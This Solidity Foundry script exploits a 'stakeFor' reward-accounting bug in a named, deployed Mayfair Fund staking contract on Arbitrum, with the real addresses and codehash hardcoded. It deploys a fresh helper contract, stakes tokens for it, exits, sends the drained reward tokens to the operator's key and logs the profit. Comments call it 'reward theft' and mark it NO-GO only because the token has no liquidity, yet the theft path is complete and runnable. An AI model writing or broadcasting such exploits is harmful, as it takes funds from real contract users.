// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IMayfairStakingX {
    function stake(uint256 pid, uint256 amount, address stakeFor, address delegatee) external;
    function exit(uint256 pid) external;
    function rewardPerToken(uint256 pid) external view returns (uint256);
    function depositedAmount(uint256 pid) external view returns (uint256);
    function paused() external view returns (bool);
    function balanceOf(uint256 pid, address account) external view returns (uint256);
    function earned(uint256 pid, address account) external view returns (uint256);
    function mayfair() external view returns (address);
}

/// @notice Fresh receiver contract required by the stakeFor bug (userInfo.amount == 0 and rewardPerTokenPaid == 0).
contract MayfairFresh {
    address public immutable owner;
    constructor(address _owner) { require(_owner != address(0), "owner"); owner = _owner; }
    modifier onlyOwner() { require(msg.sender == owner, "onlyOwner"); _; }
    function exitAndReturn(address staking, uint256 pid, address may, address to) external onlyOwner {
        IMayfairStakingX(staking).exit(pid);
        uint256 b = IERC20X(may).balanceOf(address(this));
        if (b > 0) require(IERC20X(may).transfer(to, b), "transfer");
    }
}

/// @notice Guarded script for EX-285 Mayfair Fund old Staking stakeFor reward theft.
/// VERDICT: NO-GO (MAY has zero permissionless acquisition/exit liquidity at fresh pin).
/// This package only reproduces/audits the code path if the operator already owns MAY privately.
/// Broadcast requires CONFIRM_BROADCAST=YES_EX285_ARB; keys read from env only.
contract MayfairExecute is Script {
    address constant MAY = 0xF9DF075716B2D9B95616341DC6bC64c85e56645c;
    address constant OLD_STAKING = 0x5F54638dade598B9c478EcaB330C3E62861d00C1;
    bytes32 constant OLD_STAKING_CODEHASH = 0x4eda7a99effefa862771ad2016c6a1f224db031462b2cf0ecb1f03d9ab16a6d3;

    function _preflight(address owner) internal view returns (uint256 poolBal, uint256 rpt, uint256 maxStake) {
        require(block.chainid == 42161, "chain != 42161");
        require(keccak256(OLD_STAKING.code) == OLD_STAKING_CODEHASH, "codehash changed");
        require(!IMayfairStakingX(OLD_STAKING).paused(), "paused");
        require(IMayfairStakingX(OLD_STAKING).mayfair() == MAY, "reward token mismatch");
        poolBal = IERC20X(MAY).balanceOf(OLD_STAKING);
        rpt = IMayfairStakingX(OLD_STAKING).rewardPerToken(0);
        require(poolBal > 1 && rpt > 0, "no reward reserve/rate");
        maxStake = (poolBal * 1e18) / rpt;
        require(IERC20X(MAY).balanceOf(owner) > 0, "NO-GO: owner has no MAY and no permissionless acquisition route");
    }

    function runExploit() external {
        (uint256 pk, address owner) = _env();
        (uint256 poolBal, uint256 rpt, uint256 maxStake) = _preflight(owner);
        uint256 amt = vm.envOr("MAY_STAKE", uint256(0));
        uint256 bal = IERC20X(MAY).balanceOf(owner);
        if (amt == 0) amt = maxStake < bal ? maxStake : bal;
        require(amt > 0 && amt <= bal, "insufficient MAY (NO-GO acquisition)");
        uint256 beforeBal = bal;
        vm.startBroadcast(pk);
        MayfairFresh fresh = new MayfairFresh(owner);
        IERC20X(MAY).approve(OLD_STAKING, amt);
        IMayfairStakingX(OLD_STAKING).stake(0, amt, address(fresh), address(0));
        fresh.exitAndReturn(OLD_STAKING, 0, MAY, owner);
        vm.stopBroadcast();
        uint256 afterBal = IERC20X(MAY).balanceOf(owner);
        console2.log("FRESH_HELPER", address(fresh));
        console2.log("OLD_STAKING_MAY_BEFORE", poolBal);
        console2.log("OLD_STAKING_MAY_AFTER", IERC20X(MAY).balanceOf(OLD_STAKING));
        console2.log("MAY_STAKED", amt);
        console2.log("PROFIT_MAY_WEI", afterBal > beforeBal ? afterBal - beforeBal : 0);
        console2.log("NOTE", "NO-GO: MAY has zero DEX/bridge liquidity; realized USD value is 0");
    }

    function runExit() external {
        (uint256 pk, address owner) = _env();
        address fresh = vm.envAddress("FRESH_HELPER");
        vm.startBroadcast(pk);
        MayfairFresh(fresh).exitAndReturn(OLD_STAKING, 0, MAY, owner);
        vm.stopBroadcast();
        console2.log("MAY_BALANCE_OWNER", IERC20X(MAY).balanceOf(owner));
    }

    function _env() internal view returns (uint256 pk, address owner) {
        pk = vm.envUint("PRIVATE_KEY");
        owner = vm.addr(pk);
    }
}
